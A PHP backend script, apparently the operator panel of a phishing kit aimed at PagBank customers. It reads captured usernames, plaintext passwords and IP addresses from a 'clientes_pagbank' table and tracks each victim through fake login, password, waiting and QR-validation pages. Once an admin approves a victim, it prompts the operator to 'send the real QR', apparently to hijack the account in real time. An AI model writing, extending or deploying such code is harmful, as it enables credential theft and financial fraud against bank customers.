<?php
header('Content-Type: application/json; charset=utf-8');

$DATABASE_URL = getenv("DATABASE_URL");
if (!$DATABASE_URL) {
    // Adapte para seu ambiente de teste local se necessário
    $DATABASE_URL = "host=SEU_HOST port=5432 dbname=SEU_DB user=SEU_USER password=SEU_PASS";
}

$db = pg_connect($DATABASE_URL);

if (!$db) {
    echo json_encode(["erro" => "Erro ao conectar ao banco de dados."]);
    exit;
}

$result = pg_query($db, "SELECT * FROM clientes_pagbank ORDER BY created_at DESC");

if (!$result) {
    echo json_encode(["erro" => "Erro na consulta SQL."]);
    exit;
}

$dados = [];
while ($row = pg_fetch_assoc($result)) {
    
    // --- Início da nova lógica de status com as regras personalizadas ---
    
    $status_manual = $row['status'];
    $pagina_atual = $row['current_page'];
    $status_final = ''; // Variável para o status que será exibido

    // Prioridade 1: Lógica para os status manuais do admin
    if ($status_manual === 'aprovado') {
        // NOVA REGRA: Se aprovado, a mensagem indica a próxima ação.
        $status_final = 'Usuário Na tela do QR Code, faça o envio do QR real.';

    } else if ($status_manual === 'negado') {
        // NOVA REGRA: Se negado, a mensagem é específica sobre a ação do admin.
        $status_final = 'Usuário negado pelo Admin.';

    } else {
        // Prioridade 2: Se não houver ação manual, o status é derivado da página atual.
        switch ($pagina_atual) {
            case 'login-desktop.php':
            case 'login.php':
                $status_final = 'Usuário na tela de login, aguarde pela senha.';
                break;

            case 'senha-desktop.php':
            case 'senha.php':
                $status_final = 'Usuário na tela de senha, aguardando digitação.';
                break;
            
            case 'aguarde.php':
                $status_final = 'Usuário aguardando liberação para a tela do QR Code.';
                break;

            case 'validacao.php':
            case 'validacao-mobile.php':
                 // Este caso acontece se o usuário chegar na tela de validação sem aprovação manual.
                 // A mensagem de 'aprovado' acima terá prioridade se o admin já clicou.
                $status_final = 'Usuário na tela do QR Code, faça o envio do QR real.';
                break;

            default:
                $status_final = 'Aguardando ação do usuário...';
                break;
        }
    }
    
    // --- Fim da nova lógica de status ---

    $dados[] = [
        "cliente_id"     => $row['cliente_id'] ?? '',
        "identificador"  => $row['identificador'] ?? '',
        "senha"          => $row['senha'] ?? '',
        "ip"             => $row['ip'] ?? '',
        "status"         => $status_final, // Usamos o novo status final aqui
        "created_at"     => date('Y-m-d H:i:s', strtotime($row['created_at'] ?? '')),
        "last_active_at" => $row['last_active_at'] ?? null,
        "current_page"   => $row['current_page'] ?? 'Desconhecida',
        "device_type"    => $row['device_type'] ?? 'Desconhecido'
    ];
}

echo json_encode($dados);
?>